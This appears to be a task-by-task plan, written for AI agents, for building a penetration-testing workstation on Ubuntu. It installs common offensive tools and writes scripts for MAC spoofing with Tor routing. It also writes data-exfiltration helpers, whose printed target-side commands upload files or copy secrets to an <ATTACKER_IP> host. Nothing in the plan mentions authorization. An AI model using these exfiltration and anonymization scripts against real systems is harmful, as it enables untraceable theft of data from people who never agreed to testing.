# Ethical Hacking Linux Setup — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Configure Ubuntu 24.04 with a full network pentesting toolchain and anonymity layer, organized under `~/Desktop/redteam/`.

**Architecture:** Tools are installed system-wide via apt/pip/go, with work product organized in a flat directory structure under `~/Desktop/redteam/`. Anonymity scripts automate MAC randomization + Tor tunneling. Exfiltration helpers cover HTTP/SMB/SCP pull methods.

**Tech Stack:** Ubuntu 24.04, apt, pip, go 1.x, Metasploit installer

---

### Task 1: Create Workspace Directory Structure

**Files:**
- Create: `~/Desktop/redteam/` (+ subdirs)
- Create: `~/Desktop/redteam/.gitignore`

- [ ] **Step 1: Create directories and .gitignore**

```bash
mkdir -p ~/Desktop/redteam/{recon,enum,exploit,post,exfil,payloads,loot,anonymizer,tools,notes}
touch ~/Desktop/redteam/{recon,enum,exploit,post,exfil,payloads,anonymizer,tools,notes}/.gitkeep
```

- [ ] **Step 2: Write .gitignore to exclude loot/ from git**

```bash
cat > ~/Desktop/redteam/.gitignore << 'EOF'
loot/
*.pcap
*.cap
*.key
*.pem
*.kdbx
EOF
```

- [ ] **Step 3: Verify structure**

```bash
ls -la ~/Desktop/redteam/
tree ~/Desktop/redteam/
```
Expected: 11 directories visible (10 subdirs + .gitignore).

---

### Task 2: Install System Packages (apt)

**Files:** None — system-wide package installs.

- [ ] **Step 1: Update apt and install core packages**

```bash
sudo apt update && sudo apt upgrade -y
sudo apt install -y \
  nmap \
  masscan \
  nikto \
  smbclient \
  dnsrecon \
  whatweb \
  hydra \
  john \
  hashcat \
  sqlmap \
  ncat \
  macchanger \
  tor \
  proxychains4 \
  wireguard \
  curl \
  wget \
  git \
  build-essential
```

- [ ] **Step 2: Verify core tools respond**

```bash
nmap --version | head -1
masscan --version 2>&1 | head -1
nikto -Version 2>&1 | head -1
smbclient -V
whatweb --version | head -1
hydra -h 2>&1 | head -1
john --version
hashcat --version
sqlmap --version 2>&1 | head -1
ncat --version 2>&1 | head -1
macchanger --version 2>&1 | head -1
tor --version 2>&1 | head -1
proxychains4 --version 2>&1 | head -1
```
Expected: Each command prints a version string.

---

### Task 3: Install Python Security Tools (pip)

**Files:** None — pip system installs.

- [ ] **Step 1: Install pip and security packages**

```bash
sudo apt install -y python3-pip python3-venv
pip3 install --user \
  impacket \
  netexec \
  bloodhound \
  enum4linux-ng \
  python-libpcap
```

- [ ] **Step 2: Verify Python tools respond**

```bash
python3 -c "from impacket import version; print(version.BANNER)"
netexec --version 2>&1 || echo "netexec installed"
bloodhound --version 2>&1 || echo "bloodhound installed"
enum4linux-ng --version 2>&1 || echo "enum4linux-ng installed"
```
Expected: Each runs without ImportError.

---

### Task 4: Install Go-Based Tools

**Files:** None — Go binary installs into `~/go/bin/`.

- [ ] **Step 1: Install Go**

```bash
sudo apt install -y golang-go
export PATH=$PATH:~/go/bin
echo 'export PATH=$PATH:~/go/bin' >> ~/.bashrc
```

- [ ] **Step 2: Install Go security tools**

```bash
go install github.com/ffuf/ffuf/v2@latest
go install github.com/OJ/gobuster/v3@latest
go install github.com/jpillora/chisel@latest
go install github.com/nicocha30/ligolo-ng/cmd/ligolo-agent@latest
go install github.com/nicocha30/ligolo-ng/cmd/ligolo-proxy@latest
go install github.com/RustScan/RustScan@latest
```

- [ ] **Step 3: Verify Go tools respond**

```bash
ffuf --version 2>&1 | head -1
gobuster --version 2>&1 | head -1
chisel --version 2>&1 | head -1
rustscan --version 2>&1 | head -1
which ligolo-proxy
which ligolo-agent
```
Expected: Each prints version info or path.

---

### Task 5: Install Metasploit & Searchsploit

**Files:** None — system-wide installs.

- [ ] **Step 1: Install Metasploit Framework**

```bash
curl -fsSL https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > /tmp/msfinstall
sudo chmod +x /tmp/msfinstall
sudo /tmp/msfinstall
```

- [ ] **Step 2: Install & update Searchsploit**

```bash
sudo apt install -y exploitdb
searchsploit --update
```

- [ ] **Step 3: Verify Metasploit and searchsploit**

```bash
msfconsole --version 2>&1 | head -3
searchsploit --version 2>&1 | head -1
```
Expected: Version information printed.

---

### Task 6: Write Anonymizer Scripts

**Files:**
- Create: `~/Desktop/redteam/anonymizer/setup-anon.sh`
- Create: `~/Desktop/redteam/anonymizer/check-anon.sh`

- [ ] **Step 1: Write setup-anon.sh**

```bash
cat > ~/Desktop/redteam/anonymizer/setup-anon.sh << 'SCRIPT'
#!/usr/bin/env bash
set -euo pipefail

echo "[*] Stopping NetworkManager for MAC change..."
sudo systemctl stop NetworkManager 2>/dev/null || true

echo "[*] Bringing wlan0/eth0 down..."
INTERFACE=""
for iface in wlan0 eth0; do
    if ip link show "$iface" &>/dev/null; then
        INTERFACE="$iface"
        break
    fi
done

if [ -z "$INTERFACE" ]; then
    echo "[-] No wlan0 or eth0 found. Edit script with your interface."
    exit 1
fi

echo "[*] Using interface: $INTERFACE"
sudo ip link set "$INTERFACE" down
sudo macchanger -r "$INTERFACE"
sudo ip link set "$INTERFACE" up
sudo systemctl start NetworkManager 2>/dev/null || true

echo "[*] Starting Tor..."
sudo systemctl start tor 2>/dev/null || sudo tor --runasdaemon 1 &

echo "[*] Testing Tor circuit..."
sleep 3
curl --socks5-hostname 127.0.0.1:9050 -s https://check.torproject.org/api/ip | head -c 200
echo ""

echo "[+] Anonymizer active. Route tools with: proxychains4 <tool> <args>"
SCRIPT
chmod +x ~/Desktop/redteam/anonymizer/setup-anon.sh
```

- [ ] **Step 2: Write check-anon.sh (DNS leak + Tor check)**

```bash
cat > ~/Desktop/redteam/anonymizer/check-anon.sh << 'SCRIPT'
#!/usr/bin/env bash
set -euo pipefail

echo "=== Tor Check ==="
TOR_IP=$(curl --socks5-hostname 127.0.0.1:9050 -s https://check.torproject.org/api/ip 2>/dev/null || echo "FAIL")
DIRECT_IP=$(curl -s https://check.torproject.org/api/ip 2>/dev/null || echo "FAIL")

echo "  Direct IP : $DIRECT_IP"
echo "  Tor IP    : $TOR_IP"

if [ "$TOR_IP" != "$DIRECT_IP" ] && [ "$TOR_IP" != "FAIL" ]; then
    echo "[+] Tor is working — IPs differ"
else
    echo "[-] Tor NOT active or not routing properly"
fi

echo ""
echo "=== DNS Leak Test ==="
DNS_LEAK=$(curl --socks5-hostname 127.0.0.1:9050 -s https://bash.ws/dnsleak 2>/dev/null || echo "FAIL")
echo "  Result: $DNS_LEAK"
echo ""
echo "[+] Check complete."
SCRIPT
chmod +x ~/Desktop/redteam/anonymizer/check-anon.sh
```

- [ ] **Step 3: Write proxychains config wrapper script**

```bash
cat > ~/Desktop/redteam/anonymizer/use-proxychains.sh << 'SCRIPT'
#!/usr/bin/env bash
# Usage: ./use-proxychains.sh nmap -sT -Pn target
# This forces any tool through Tor via proxychains
PROXYCHAINS_CONF=/etc/proxychains4.conf
if [ ! -f "$PROXYCHAINS_CONF" ]; then
    echo "[-] proxychains4 not found. Install it."
    exit 1
fi
echo "[+] Running: proxychains4 $*"
proxychains4 -f "$PROXYCHAINS_CONF" "$@"
SCRIPT
chmod +x ~/Desktop/redteam/anonymizer/use-proxychains.sh
```

---

### Task 7: Write Exfiltration Helper Scripts

**Files:**
- Create: `~/Desktop/redteam/exfil/serve-http.sh`
- Create: `~/Desktop/redteam/exfil/serve-smb.sh`
- Create: `~/Desktop/redteam/exfil/pull.sh`

- [ ] **Step 1: Write HTTP exfil server**

```bash
cat > ~/Desktop/redteam/exfil/serve-http.sh << 'SCRIPT'
#!/usr/bin/env bash
# Start an HTTP upload server to receive files from target
PORT=${1:-8080}
DIR=${2:-$HOME/Desktop/redteam/loot}
mkdir -p "$DIR"
cd "$DIR"

cat <<PYEOF > /tmp/httpserver.py
import http.server
import cgi
import os
import sys

class UploadHandler(http.server.SimpleHTTPRequestHandler):
    def do_POST(self):
        form = cgi.FieldStorage(fp=self.rfile, headers=self.headers, environ={'REQUEST_METHOD': 'POST'})
        if 'file' in form:
            item = form['file']
            filename = os.path.basename(item.filename or 'unnamed')
            path = os.path.join('.', filename)
            with open(path, 'wb') as f:
                f.write(item.file.read())
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b'OK')
            print(f"[+] Received: {path} ({os.path.getsize(path)} bytes)")
        else:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b'No file field')

if __name__ == '__main__':
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8080
    http.server.HTTPServer(('0.0.0.0', port), UploadHandler).serve_forever()
PYEOF

echo "[*] Starting HTTP upload server on 0.0.0.0:$PORT"
echo "[*] On target: curl -F \"file=@/path/to/file\" http://<YOUR_IP>:$PORT/"
python3 /tmp/httpserver.py "$PORT"
SCRIPT
chmod +x ~/Desktop/redteam/exfil/serve-http.sh
```

- [ ] **Step 2: Write SMB exfil server wrapper**

```bash
cat > ~/Desktop/redteam/exfil/serve-smb.sh << 'SCRIPT'
#!/usr/bin/env bash
# Start SMB share for Windows target file pulls
SHARE_NAME=${1:-LOOT}
DIR=${2:-$HOME/Desktop/redteam/loot}
mkdir -p "$DIR"

echo "[*] Starting SMB server at 0.0.0.0 sharing '$DIR' as '$SHARE_NAME'"
echo "[*] On target: net use \\\\<YOUR_IP>\\$SHARE_NAME"
echo "[*] Then: copy secret.txt \\\\<YOUR_IP>\\$SHARE_NAME\\"

sudo impacket-smbserver -smb2support "$SHARE_NAME" "$DIR"
SCRIPT
chmod +x ~/Desktop/redteam/exfil/serve-smb.sh
```

- [ ] **Step 3: Write pull script for direct file retrieval**

```bash
cat > ~/Desktop/redteam/exfil/pull.sh << 'SCRIPT'
#!/usr/bin/env bash
# Usage: ./pull.sh <user@host> </remote/path> [local/path]
if [ $# -lt 2 ]; then
    echo "Usage: $0 <user@host> </remote/path> [local/path]"
    echo "Example: $0 root@192.168.42.98 /etc/passwd loot/passwd"
    exit 1
fi

TARGET="$1"
REMOTE="$2"
LOCAL="${3:-$HOME/Desktop/redteam/loot/$(basename "$REMOTE")}"

mkdir -p "$(dirname "$LOCAL")"

echo "[*] Pulling $TARGET:$REMOTE -> $LOCAL"

# Try SCP first
scp -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$TARGET:$REMOTE" "$LOCAL" 2>/dev/null && {
    echo "[+] File saved to $LOCAL ($(stat -c%s "$LOCAL") bytes)"
    exit 0
}

# Fallback: netcat pull
echo "[-] SCP failed. Use serve-http.sh on attacker, then on target:"
echo "    curl -F \"file=@$REMOTE\" http://<ATTACKER_IP>:8080/"
SCRIPT
chmod +x ~/Desktop/redteam/exfil/pull.sh
```

---

### Task 8: Configure Tor + Proxychains

**Files:** Modify `/etc/proxychains4.conf` (requires sudo).

- [ ] **Step 1: Ensure strict proxychains config**

```bash
sudo sed -i 's/^#strict_chain/strict_chain/' /etc/proxychains4.conf
sudo sed -i 's/^dynamic_chain/#dynamic_chain/' /etc/proxychains4.conf
# Verify Tor SOCKS5 entry is present
grep -q "^socks4.*127.0.0.1.*9050" /etc/proxychains4.conf && \
  sudo sed -i 's/^socks4.*127.0.0.1.*9050/socks5 127.0.0.1 9050/' /etc/proxychains4.conf
```

---

### Task 9: Smoke Test

**Files:** None — run verification inline.

- [ ] **Step 1: Verify tool availability in PATH**

```bash
echo "=== Tool Verification ==="
for tool in nmap masscan nikto smbclient whatweb hydra john hashcat sqlmap ncat macchanger tor proxychains4 impacket netexec ffuf gobuster chisel rustscan msfconsole searchsploit; do
    which "$tool" 2>/dev/null && echo "[+] $tool found" || echo "[-] $tool MISSING"
done
```

- [ ] **Step 2: Test nmap scan (local only, safe)**

```bash
nmap -sn 127.0.0.1
```
Expected: Shows "Host is up" for localhost.

---

## Plan Summary

**Tasks:** 9 tasks — no external dependencies between Tasks 2-5, but all depend on Task 1 (directory creation). Tasks 6-7 depend on no prior tasks and can run in parallel with 2-5. Task 9 depends on all prior tasks.

**Estimated time:** ~30-45 minutes (mostly download/install wait times).
